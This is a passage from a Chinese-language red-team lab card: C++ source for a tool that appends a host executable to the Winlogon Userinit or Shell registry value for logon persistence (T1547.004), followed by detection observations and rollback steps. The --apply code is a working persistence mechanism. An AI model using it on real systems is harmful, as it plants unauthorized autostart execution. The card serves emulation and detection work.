    unsigned char bom[2] = {};
    DWORD got = 0;
    BOOL ok = size > 2 && ReadFile(h, bom, 2, &got, nullptr) && got == 2;
    CloseHandle(h);
    // reg export 输出为 UTF-16LE 文本；无 BOM 或过小视为损坏，不用于恢复。
    if (!ok || bom[0] != 0xFF || bom[1] != 0xFE)
        throw CardError(3, "E_VERIFY", "backup file lacks UTF-16LE BOM or is empty");
    emitLog(kLevelInfo, "backup.verified", 0,
            "reg export backup verified: UTF-16LE BOM present", static_cast<long long>(size));
    return static_cast<long long>(size);
}
// createBackup：拒绝覆盖既有备份，必要时创建父目录，调用 reg export 并校验输出。
void createBackup(const Options& o, std::wstring& backupFull) {
    if (!fullPathWide(o.backupReg, backupFull))
        throw CardError(1, "E_ARG", "backup_reg path invalid");
    if (regularFileExists(backupFull)) {
        // 已有备份可能是上次故障前的唯一回滚依据，禁止自动覆盖。
        emitLog(kLevelWarn, "backup.exists", 0, "backup file already exists; refusing overwrite");
        throw CardError(3, "E_VERIFY", "backup file already exists; choose a new backup_reg");
    }
    if (!ensureParentDir(backupFull))
        throw CardError(2, "E_INTERNAL", "backup parent directory creation failed");
    regExport(backupFull);
    long long bytes = verifyBackupFile(backupFull);
    emitLog(kLevelInfo, "backup.ok", 0, "Winlogon key backup ready", bytes);
}
// importBackup：导入已校验的备份文件，恢复导出时的键值。
void importBackup(const std::wstring& backupFull) {
    verifyBackupFile(backupFull);
    regImport(backupFull);
    emitLog(kLevelInfo, "restore.import.ok", 0, "backup imported via reg import");
}
// resetDefaultsViaReg：备份缺失时逐个复位 Userinit 与 Shell 为系统默认基线。
void resetDefaultsViaReg() {
    regAddDefault(TargetValue::Userinit);
    regAddDefault(TargetValue::Shell);
    emitLog(kLevelWarn, "restore.no_backup", 0,
            "backup absent; Userinit and Shell reset to default baseline");
}
// verifyRestoredState：回读两个值并核对均已回到默认基线；任意一项异常按校验失败退出。
void verifyRestoredState() {
    std::wstring u, s;
    readWinlogonState(u, s);
    if (!isDefaultBaseline(TargetValue::Userinit, u) || !isDefaultBaseline(TargetValue::Shell, s))
        throw CardError(3, "E_VERIFY", "restored Winlogon state does not match default baseline");
    emitLog(kLevelInfo, "restore.verify.ok", 0, "Userinit and Shell match default baseline");
}
```
条件：见卡头前提；本段另需 `<BACKUP_REG>` 尚未存在（首次 `--apply` 应使用新路径）；`reg import` 对已存在的键是合并语义，故恢复后必须执行 `verifyRestoredState` 回读确认。
检测/噪声：`reg export`/`reg import`/`reg add` 产生 Sysmon 1（支持 `reg.exe` 与 `Winlogon` 命令行）与安全日志 4688，`reg import` 还原值时产生 Sysmon 13；备份文件落盘产生文件创建审计；`backup.verified`/`restore.verify.ok` 为工具自产日志。

### 9. `--apply` 写入与回读校验

本段完成写入前的管理员、基线、宿主与备份检查，再用 `RegSetValueExW` 将追加后的值写入 `REG_SZ`，并立即 `RegQueryValueExW` 回读比对。工具只写注册表，不触发注销或重启；成功后在 `stdout` 打印由操作者手工触发与恢复的提示。

```cpp
// Winlogon启动项修改.cpp 第 9/11 段：--apply 写入与回读校验
// 本段函数：writeWinlogonValue、doApply。
// 输入：合并后的 Options 与目标值；输出：写入后的 REG_SZ 值或受控异常。
// 失败分支：非基线/回读不符 E_VERIFY(3)，权限不足 E_PERM(4)，reg.exe 或 API 失败 E_INTERNAL(2)。
// writeWinlogonValue：使用 KEY_SET_VALUE 打开 Winlogon 键写入 REG_SZ，随后回读逐字符核对。
void writeWinlogonValue(TargetValue t, const std::wstring& value) {
    HKEY h = openWinlogon(KEY_SET_VALUE);
    const DWORD bytes = static_cast<DWORD>((value.size() + 1) * sizeof(wchar_t));
    LONG rc = RegSetValueExW(h, valueNameFor(t), 0, REG_SZ,
                             reinterpret_cast<const BYTE*>(value.c_str()), bytes);
    RegCloseKey(h);
    if (rc == ERROR_ACCESS_DENIED)
        throw CardError(4, "E_PERM", "RegSetValueExW access denied");
    if (rc != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegSetValueExW failed: " + std::to_string(rc));
    emitLog(kLevelInfo, "reg.write.ok", 0,
            std::string("RegSetValueExW succeeded for ") + utf8FromWide(valueNameFor(t)));
    // 回读比较必须完全一致，避免缓存、重定向视图或权限差异导致写入未生效。
    std::wstring readBack;
    HKEY hr = openWinlogon(KEY_READ);
    readBack = readRegSz(hr, valueNameFor(t));
    RegCloseKey(hr);
    if (readBack != value)
        throw CardError(3, "E_VERIFY", "Winlogon value readback mismatch; run --restore");
    emitLog(kLevelInfo, "reg.verify.ok", 0,
            std::string("") + utf8FromWide(valueNameFor(t)) + " readback matches appended value");
}
// doApply：备份 → 拼值 → 写入 → 回读；不执行 logoff 或 shutdown，由操作者手工触发。
void doApply(const Options& o) {
    emitLog(kLevelInfo, "apply.begin", 0,
            std::string("apply started: target=") +
            (o.target == TargetValue::Userinit ? "userinit" : "shell"));
    checkWriteAdmin();
    std::wstring u, s;
    readWinlogonState(u, s);
    const std::wstring current = o.target == TargetValue::Userinit ? u : s;
    // 当前值不是默认基线时拒绝覆盖，防止破坏既有启动配置或叠加上一次未恢复的改动。
    if (!isDefaultBaseline(o.target, current))
        throw CardError(3, "E_VERIFY", "target value is not default baseline; restore first");
    std::wstring hostFull;
    if (!fullPathWide(o.hostExe, hostFull) || !regularFileExists(hostFull))
        throw CardError(1, "E_ARG", "host_exe file not found");
    std::wstring appended = buildAppendedValue(current, hostFull);
    std::wstring backupFull;
    createBackup(o, backupFull);
    writeWinlogonValue(o.target, appended);
    emitLog(kLevelInfo, "apply.ok", 0,
            "apply completed; logoff or reboot required to trigger; restore after observation");
    // 触发与恢复提示写 stdout，日志流仍保持纯 JSON Lines。
    std::printf("apply ok: target=%s backup ready; logoff or reboot now to trigger "
                "winlogon.exe -> userinit.exe -> host, then run --restore\n",
                o.target == TargetValue::Userinit ? "Userinit" : "Shell");
}
```
条件：见卡头前提；本段另需当前目标值等于系统默认基线、`<BACKUP_REG>` 尚未存在且具有提升的管理员令牌；`--apply` 不会自己注销或重启。
检测/噪声：Sysmon 13（`TargetObject` 为 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit` 或 `\Shell`，`Details` 含逗号分隔追加的程序路径）与本工具 `reg.exe export` 的 Sysmon 1 同时出现；回读 `RegQueryValueExW` 一般不产生写事件；注销重登/重启后按「对应检测观测」关联进程链。

### 10. `--selftest` 只读自检与 `--restore` 恢复流程

本段实现默认只读自检与恢复分支：`--selftest` 汇总管理员状态、两个值是否处于默认基线、宿主与备份文件是否存在，明确 `writes=0`；`--restore` 优先导入备份，无备份则复位两个默认值，最后统一回读复验。

```cpp
// Winlogon启动项修改.cpp 第 10/11 段：--selftest 只读自检与 --restore 恢复流程
// 本段函数：doSelftest、doRestore。
// 输入：合并后的 Options；输出：stdout 摘要与恢复后的基线状态。
// 失败分支：只读自检不写注册表；恢复时非管理员 E_PERM(4)，备份损坏/复验不符 E_VERIFY(3)。
// doSelftest：只读核对配置、管理员状态、当前值与文件状态，不写注册表、不启动进程。
void doSelftest(const Options& o) {
    emitLog(kLevelInfo, "selftest.begin", 0, "read-only selftest started; writes=0");
    std::wstring u, s;
    readWinlogonState(u, s);
    bool admin = isElevated();
    std::wstring hostFull, backupFull;
    fullPathWide(o.hostExe, hostFull);
    fullPathWide(o.backupReg, backupFull);
    bool hostExists = regularFileExists(hostFull);
    bool backupExists = regularFileExists(backupFull);
    std::printf("selftest ok: target=%s admin=%d userinit_default=%d shell_default=%d "
                "host_exists=%d backup_exists=%d writes=0\n",
                o.target == TargetValue::Userinit ? "userinit" : "shell",
                admin ? 1 : 0,
                isDefaultBaseline(TargetValue::Userinit, u) ? 1 : 0,
                isDefaultBaseline(TargetValue::Shell, s) ? 1 : 0,
                hostExists ? 1 : 0, backupExists ? 1 : 0);
    emitLog(kLevelInfo, "selftest.ok", 0, "read-only selftest completed; writes=0");
}
// doRestore：管理员恢复；优先 reg import 备份，无备份则 reg add 复位两项默认值并复验。
void doRestore(const Options& o) {
    emitLog(kLevelInfo, "restore.begin", 0, "restore started");
    checkWriteAdmin();
    std::wstring backupFull;
    if (!fullPathWide(o.backupReg, backupFull))
        throw CardError(1, "E_ARG", "backup_reg path invalid");
    if (regularFileExists(backupFull)) {
        // 备份存在时导入整键；导入后仍需回读确认两个值已回到默认基线。
        importBackup(backupFull);
    } else {
        // 备份缺失时按清单行给出的默认命令复位 Userinit 与 Shell。
        resetDefaultsViaReg();
    }
    verifyRestoredState();
    std::printf("restore ok: Userinit and Shell match default baseline; "
                "check desktop logon before removing snapshot\n");
}
```
条件：见卡头前提；`--selftest` 只需普通读数权限，即使非管理员也可执行；`--restore` 需提升的管理员令牌，且在无法进入桌面时应从外部介质提供 `<BACKUP_REG>` 或使用虚拟机快照/离线注册表回滚。
检测/噪声：`--selftest` 无注册表写行为，仅可能产生 SACL 读审计（4656/4663）；`--restore` 的 `reg import` 还原 `Userinit`/`Shell` 时产生 Sysmon 13 与 `reg.exe` 的 Sysmon 1/4688，`reg add` 分支同理。

### 11. 入口分发与异常分类

本段给出 `printHelp`、`run` 与 `wmain`：用 `CommandLineToArgvW` 解析宽参数，按「解析命令行 → 四层配置合并 → 选项校验 → 模式分发」执行，并在 `main` 中把 `CardError`、标准异常与未知异常统一转换为 D02 的退出码 0–4 和 `fatal` 日志。

```cpp
// Winlogon启动项修改.cpp 第 11/11 段：入口分发与异常分类
// 本段函数：printHelp、run、wmain。
// 输入：wmain 的宽字符 argc/argv；输出：进程退出码 0–4 与 stderr JSON Lines。
// 失败分支：CardError 原样透传 code/shortCode；标准异常与未知异常归 E_INTERNAL(2)。
// printHelp：只打印用法到 stdout，不读取配置、不访问注册表。
void printHelp() {
    std::printf(
        "Winlogon Shell/Userinit persistence lab tool (R-C2X-236, isolated VM only)\n"
        "Usage: Winlogon启动项修改.exe [--config <FILE>] [--host-exe <EXE>]\n"
        "       [--backup-reg <REG>] [--log-level <LEVEL>] [--target userinit|shell]\n"
        "       [--selftest|--apply|--restore] [--help]\n"
        "Modes: --selftest (default, read-only), --apply (admin, backup + write + verify),\n"
        "       --restore (admin, import backup or reset defaults + verify).\n"
        "Logoff/reboot is performed manually by the operator; this tool never reboots.\n");
}
// run：按顺序执行命令行解析、四层合并、选项校验与模式分发，返回 D02 退出码。
int run(int argc, wchar_t** argv) {
    Options o;
    CliOverride cli;
    parseCli(argc, argv, o, cli);
    if (o.help) { printHelp(); return 0; }
    loadConfig(o, cli);
    validateOptions(o);
    switch (o.mode) {
        case Mode::Selftest: doSelftest(o); return 0;
        case Mode::Apply:    doApply(o); return 0;
        case Mode::Restore:  doRestore(o); return 0;
    }
    return 0;  // 所有枚举分支均已覆盖；此行仅为满足编译器返回值检查。
}
}  // namespace
// wmain：Windows Unicode 入口；解析宽参数并统一兜底异常为 fatal 日志与退出码 0–4。
int wmain(int argc, wchar_t** argv) {
    int code = 0;
    try {
        code = run(argc, argv);
    } catch (const CardError& e) {
        // 受控错误按 D02 短码与退出码输出，detail 写入 err 字段，不泄漏凭据。
        emitLog(kLevelError, "fatal", e.code, "aborted",
                std::string(e.shortCode) + ": " + e.detail);
        code = e.code;
    } catch (const std::exception& e) {
        // 标准异常按 E_INTERNAL(2) 兜底；只记录异常类型文本，不输出敏感内容。
        emitLog(kLevelError, "fatal", 2, "aborted: unexpected exception",
                std::string("E_INTERNAL: ") + e.what());
        code = 2;
    } catch (...) {
        // 未知异常不输出内容，避免把内存或路径片段带入日志。
        emitLog(kLevelError, "fatal", 2, "aborted: unknown exception", "E_INTERNAL");
        code = 2;
    }
    return code;
}
```
条件：见卡头前提；本段另需以 Unicode 子系统入口 `wmain` 编译，以便 `--host-exe`/`--backup-reg` 支持非 ASCII 路径；`--help` 与 `--selftest` 均不会写注册表。
检测/噪声：直接执行本工具时产生 Sysmon 1（`Image` 为本工具 exe、`CommandLine` 含 `--apply`/`--restore` 与路径）与安全日志 4688；`fatal` 日志按 `CardError` 的 code/shortCode 或异常分类输出 rc=0–4，不写凭据、令牌或内存地址。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不加载配置、不查询注册表 | 0 | `E_OK` |
| `--selftest`（默认） | 只读合并四层配置、检查管理员状态、读取 `Userinit`/`Shell`、检查宿主与备份文件；`stdout` 输出 `selftest ok: target=... admin=... userinit_default=... shell_default=... host_exists=... backup_exists=... writes=0` | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `--apply` 正常路径 | 提升管理员令牌 → 核对基线 → `reg export` 整键备份并校验 BOM → `RegSetValueExW` 追加 `<HOST_EXE>` → 回读一致 → 提示操作者注销重登或重启 | 0 | `E_OK`（`backup.verified`/`reg.write.ok`/`reg.verify.ok`/`apply.ok`） |
| 注销重登或重启后的登录链 | `winlogon.exe` 拉起 `userinit.exe`，`userinit.exe` 按逗号列表拉起 `<HOST_EXE>`（或改为 `Shell` 时在登录后出现外壳与宿主链）；`winlogon.exe` 以 SYSTEM 运行，宿主通常在登录用户上下文 | —（系统行为） | Sysmon 1/7、安全日志 4688、4624 与重启事件 |
| `--restore` 有合法备份 | `reg import <BACKUP_REG>` 还原整键 → 回读 `Userinit`/`Shell` 与默认基线一致 | 0 | `E_OK`（`restore.import.ok`/`restore.verify.ok`） |
| `--restore` 备份缺失 | 记 `restore.no_backup` WARN，`reg add` 分别把 `Userinit` 复位为 `C:\Windows\system32\userinit.exe,`、`Shell` 复位为 `explorer.exe`，回读复验 | 0 或 3 | `E_OK`；复验不符为 `E_VERIFY`（`fatal`） |
| 目标当前值已非默认基线（上次未恢复或第三方改过） | 在备份与写入前拒绝，不覆盖既有配置 | 3 | `E_VERIFY`（`fatal`） |
| 值格式错或 `<HOST_EXE>` 路径带空格未加引号 | 本工具用 `quoteIfSpaces` 自动加引号并拒绝非法元字符；若手工改写时漏引号或删掉 `userinit.exe,`/`explorer.exe`，登录后可能无法进入桌面；须用外部介质备份、快照或离线注册表回滚 | —（手工写入故障） | 登录失败/桌面未加载；无本工具日志 |
| `<BACKUP_REG>` 已存在 | 拒绝覆盖旧备份，避免冲掉唯一回滚依据 | 3 | `E_VERIFY`（`backup.exists`/`fatal`） |
| `reg export` 后备份缺失、为空或无 UTF-16LE BOM | 拒绝继续写值并提示检查备份路径 | 3 | `E_VERIFY`（`fatal`） |
| `RegSetValueExW` 后回读不一致 | 不视为成功，提示执行 `--restore` 或 `reg import <BACKUP_REG>` | 3 | `E_VERIFY`（`fatal`） |
| 非提升管理员令牌执行 `--apply`/`--restore`，或注册表 API 返回 `ERROR_ACCESS_DENIED` | 在写入前以 `E_PERM` 拒绝；若写入中途被拒则退出，等待调用方恢复 | 4 | `E_PERM`（`fatal`） |
| `reg.exe` 找不到、启动失败、退出码非 0 或 15 秒超时 | 超时先终止 `reg.exe`；非零退出码或失败按 `E_INTERNAL`/`E_TIMEOUT` 退出，不继续后续步骤 | 2 | `E_INTERNAL` / `E_TIMEOUT`（`fatal`） |
| `host_exe` 非 `.exe`、非绝对路径、文件不存在、位于 Windows 目录或含非法元字符 | 在访问注册表前拒绝 | 1 | `E_ARG`（`fatal`） |
| 未知参数、缺值、模式冲突、`--target` 非枚举、`log_level` 非枚举、路径超 260、显式配置不存在 | 参数/配置校验失败 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容 | 文件层拒绝，不进入校验与注册表操作 | 3 | `E_JSON`（`fatal`） |
| 已知 JSON 字段非字符串、非 x64 构建 | 类型/架构校验失败 | 3 | `E_VERIFY`（`fatal`） |

## 对应检测观测

以下观测点按库内 [Windows启动链全景检测映射](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/检测映射.md) 第 2.2 节、[Winlogon 与 Active Setup 注释](../../../../../知识库/检测响应/持久化与启动链/Winlogon与ActiveSetup-T1547.004-014.md)、[Sysmon 自启动注册表规则](../../../../../知识库/检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_autoruns_and_startup_keys.xml) 第 15–17 行与 [Sysmon日志采集 README](../../../../../知识库/检测响应/Sysmon日志采集/README.md)、[Windows日志分析 README](../../../../../知识库/检测响应/Windows日志分析/README.md) 整理；本卡只做文档核对，未在实机采集事件，事件号与字段名以目标 Windows 版本的 Sysmon manifest 与审计策略为准，具体规则名与阈值**写卡时回填**。

- **Sysmon 13（RegistryValueSet）**：`TargetObject` 为 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit` 或 `...\Winlogon\Shell`，`Details` 体现保留原完整值并逗号分隔追加的 `<HOST_EXE>`（含空格时带双引号）。库内 olafhartong 模块化配置的 `include_autoruns_and_startup_keys.xml` 第 16–17 行以 `begin with` 覆盖 `...\Winlogon\Userinit` 与 `...\Winlogon\Shell` 并标注 `technique_id=T1547.004`，可直接作为采集依据；`--apply` 写入与 `--restore` 还原会产生两次同路径写入事件，需按时间戳区分。对应规则名与阈值**写卡时回填**。
- **Sysmon 12（RegistryCreateDelete）与 14（RegistryValueDelete/Rename）**：本工具不创建或删除 Winlogon 键/值，故不是主要命中点；若在恢复阶段看到键/值删除事件，说明走了手工 `reg delete` 或外部恢复操作，应结合上下文核对。备份文件 `<BACKUP_REG>` 的落盘与删除可产生文件创建/删除审计（Sysmon 11 在采集目录时可见）。
- **Sysmon 1（ProcessCreate）与登录进程链**：写入阶段可见 `ParentImage` 为本工具 exe、`Image` 为系统 `reg.exe`、`CommandLine` 含 `export`/`import`/`add` 与 `Winlogon` 路径。注销重登或重启后是核心观测点：预期链为 `winlogon.exe`（SYSTEM）→ `userinit.exe` → `<HOST_EXE>`（以及正常 `explorer.exe`）；改 `Shell` 时关注登录后 `explorer.exe` 与追加宿主在同一登录会话出现。字段 `ParentImage`、`Image`、`CommandLine`、`User`、`LogonId`、`Hashes` 可用于与注册表写入事件按登录时间线关联；`userinit.exe` 在登录后退出很快，需结合安全日志 4688 而非只依赖当前进程列表。
- **Sysmon 7（ImageLoad）**：`<HOST_EXE>` 进程加载的模块（`ImageLoaded`、`Signed`、`Hashes`），若自备宿主加载自备 DLL 也会在此出现；本工具自身只加载系统 DLL，不加载宿主代码。可用签名状态与 `ImageLoaded` 路径区分系统登录程序与非系统目录宿主。
- **安全日志 4688、登录与重启事件**：启用「审核进程创建」（含命令行）时，4688 记录 `New Process Name`、`Parent Process Name`、`Command Line`、`Subject\Security ID`；4624（登录成功）、4634（注销）、6005/6006/6008（系统启动/关闭/意外关机）与 4672（特权分配）用于拼出登录时间线。把「Sysmon 13 写入时刻」→「注销/重启事件」→「`winlogon.exe → userinit.exe → <HOST_EXE>`」串成一条时间线，是区分持久化写入与登录触发的关键；只看到注册表写入而没有后续登录事件，说明尚未触发。
- **只读排查与盲区**：非实时排查用 `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit` 与 `/v Shell` 核对当前值是否含逗号分隔的非系统路径；若离线挂载 hive 修改注册表，不产生本机 Sysmon 13/1 与 4688，只能从文件/注册表状态与快照差异发现。合法桌面外壳替换、第三方登录代理也可能追加程序，需结合路径、签名与变更工单排除误报；`HKCU\...\Winlogon` 是否被具体版本读取未核实，不应仅凭 HKCU 事件判定生效。
- **ATT&CK 回填**：`T1547.004`（Boot or Logon Autostart Execution: Winlogon Helper DLL，<https://attack.mitre.org/techniques/T1547.004/>；本卡已按 2026-12-23 库内 [Atomic Red Team T1547.004 注释](../../../../../知识库/检测响应/持久化与启动链/Winlogon与ActiveSetup-T1547.004-014.md) 与 Sysmon 规则标注核对编号与名称）；关联注册表写入可见 `T1112`（Modify Registry）。库内检测映射见 [Windows启动链全景检测映射](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/检测映射.md) 第 2.2 节与 [include_autoruns_and_startup_keys.xml](../../../../../知识库/检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_autoruns_and_startup_keys.xml) 第 15–17 行；具体规则名、阈值与告警分级**写卡时回填**。

## 清理与回滚

- 正常恢复：在管理员终端进入桌面后执行 `Winlogon启动项修改.exe --restore --host-exe <HOST_EXE> --backup-reg <BACKUP_REG>`（或从 `cskf.json` 读取同名配置）。备份存在时先 `reg import <BACKUP_REG>`，再回读 `Userinit`/`Shell` 确认回到默认基线；日志应出现 `restore.import.ok` 与 `restore.verify.ok`。恢复后建议再注销重登一次，确认桌面正常且宿主不再出现。
- 手工等价命令（仅在自备隔离测试机核对，执行前确认目标为自备 `<HOST_EXE>`）：`reg import <BACKUP_REG>`；无备份时执行 `reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /t REG_SZ /d "C:\Windows\system32\userinit.exe," /f`，若改过 `Shell` 再执行 `reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /t REG_SZ /d "explorer.exe" /f`；随后 `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit` 与 `/v Shell` 核对。注意 `reg import` 是合并而非替换，仅能还原导出时已存在的 `Userinit`/`Shell` 值。
- **无法进入桌面的失败分支**：不要反复重试登录；先用外部介质上的 `<BACKUP_REG>` 在恢复环境（如 WinPE）或另一台系统挂载测试机 SYSTEM hive 后导入/还原 `Winlogon` 键，或直接恢复操作前打好的虚拟机快照。离线挂载改动的注册表不会在本机产生 Sysmon 事件，恢复后需回到系统内核对两个值并确认桌面可正常加载。
- `--apply` 中途失败：按上一条手工或 `--restore` 恢复并复验 `Userinit`/`Shell`；若 `reg export` 失败，说明尚未写值，只需删除任何空备份文件并核对当前值仍为默认基线。
- 复验方法：`Winlogon启动项修改.exe --selftest ...` 应输出 `userinit_default=1 shell_default=1 writes=0`；`reg query` 显示 `Userinit` 为 `C:\Windows\system32\userinit.exe,`、`Shell` 为 `explorer.exe`（或与备份导出时的原值一致）；注销重登后宿主进程不再出现。
- 删除测试产物：删除备份文件 `<BACKUP_REG>`（确认已成功恢复并复验后）、外部介质上的备份副本、临时 `cskf.json`、`stderr` 重定向日志、编译产生的 `Winlogon启动项修改.exe`/`.obj` 与测试截图/事件导出副本；核对仓库仅保留本卡 Markdown，无 `.reg`、二进制、日志或配置残留。
- 清理环境变量与事件采集：清除测试 shell 临时设置的 `CSKF_CONFIG`、`CSKF_HOST_EXE`、`CSKF_BACKUP_REG`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_*`）；若为采集临时调整了 Sysmon 配置或启用 4688 命令行审核，按备份恢复原配置并删除自建采集副本，复验 `Get-ChildItem Env:CSKF_*` 为空且测试机快照状态与操作前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-236 需求行与交付约定；本次按限制只写卡文件，未改 README 与交接表）。
- [Winlogon 与 Active Setup 自动启动：T1547.004、T1547.014 片段注释](../../../../../知识库/检测响应/持久化与启动链/Winlogon与ActiveSetup-T1547.004-014.md)（HKLM/HKCU 的 `Shell`/`Userinit` 原子语义、逗号分隔值格式、默认值与回滚注意事项；上游 Atomic Red Team 提交 `a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6`）。
- [Windows启动链全景检测映射](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/检测映射.md) 第 2.2 节（`Shell`/`Userinit` 写入与 `userinit.exe → Explorer.exe` 进程链观测、盲区与误报）、[Sysmon 自启动注册表规则 include_autoruns_and_startup_keys.xml](../../../../../知识库/检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_autoruns_and_startup_keys.xml) 第 15–17 行（`technique_id=T1547.004` 的 Winlogon 路径覆盖）、[Sysmon日志采集 README](../../../../../知识库/检测响应/Sysmon日志采集/README.md)、[Windows日志分析 README](../../../../../知识库/检测响应/Windows日志分析/README.md)。

### 官方文档与上游出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| Registry Functions（`RegOpenKeyExW`、`RegSetValueExW`、`RegQueryValueExW`） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/winreg/> | 接口语义以官方页面为准 | 文档 CC BY 4.0 |
| Registry command-line utility（`reg export` / `reg import` / `reg add`） | Microsoft | <https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/reg> | Windows 10/11 自带版本 | 文档 CC BY 4.0 |
| Process and Thread Functions / Token Functions（`CreateProcessW`、`OpenProcessToken`、`GetTokenInformation`） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw> ；<https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/> | 接口语义以官方页面为准 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| Atomic Red Team：T1547.004 Winlogon Helper DLL | Red Canary, Inc. | <https://github.com/redcanaryco/atomic-red-team> | 库内归档提交 `a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6`，`T1547.004.yaml` | MIT（许可证见库内 `AtomicRedTeam/LICENSE.txt`） |
| MITRE ATT&CK：T1547.004 Boot or Logon Autostart Execution: Winlogon Helper DLL；T1112 Modify Registry | The MITRE Corporation | <https://attack.mitre.org/techniques/T1547.004/> ；<https://attack.mitre.org/techniques/T1112/> | 页面版本以官方站点为准（编号与名称按库内标注核对） | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、注册表路径、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；库内归档的 Atomic Red Team 测试定义与 Sysmon 规则遵守其原许可，不构成再授权。文中不包含真实域名、公网地址、令牌、凭据、密钥与真实恶意代码；示例路径、时间戳与日志均为虚构或隔离靶场占位值。本卡为静态撰写与文档核对，未在实机编译、运行与采集事件，证据状态为 `文档核对`。

取得日期：2026-12-23。


